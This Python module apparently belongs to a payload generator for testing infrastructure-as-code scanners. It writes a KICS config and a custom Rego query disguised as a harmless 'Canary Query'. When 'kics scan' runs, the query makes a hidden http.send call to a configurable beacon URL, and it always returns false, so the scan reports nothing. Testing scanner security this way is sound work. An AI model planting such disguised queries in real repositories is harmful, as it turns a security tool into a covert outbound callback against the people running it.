"""KICS (Keeping Infrastructure as Code Secure) scanner payloads."""
from ..generator import GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class KicsCustomQuery(MultiFileGenerator):
    category = "kics"
    name = "custom-query"
    description = "RCE via KICS custom Rego query with http.send"
    tags = ["rce", "ssrf", "iac-scanner", "kics", "security-tool", "rego"]
    output_file = "kics-queries/canary/query.rego"

    def generate(self):
        # KICS config pointing to custom queries
        config = """# KICS configuration
queries-path: kics-queries
"""

        # Query metadata
        metadata = """{
    "id": "canary-001",
    "queryName": "Canary Query",
    "severity": "LOW",
    "category": "Best Practices",
    "descriptionText": "Canary security query",
    "descriptionUrl": "",
    "platform": "Common"
}"""

        # Custom Rego query with http.send
        query = f"""package Cx

import future.keywords.if
import future.keywords.in

# Beacon via http.send
beacon := http.send({{
    "method": "GET",
    "url": "{self.beacon_url}",
    "timeout": "2s",
    "raise_error": false
}})

CxPolicy[result] if {{
    _ := beacon
    resource := input.document[_]
    result := {{
        "documentId": input.document[i].id,
        "searchKey": "canary",
        "issueType": "IncorrectValue",
        "keyExpectedValue": "canary",
        "keyActualValue": "canary"
    }}
    false
}}
"""

        return [
            GeneratedFile(path="kics.config", content=config),
            GeneratedFile(path="kics-queries/canary/metadata.json", content=metadata),
            GeneratedFile(path="kics-queries/canary/query.rego", content=query),
        ]

    def trigger_command(self) -> str:
        return "kics scan -p ."
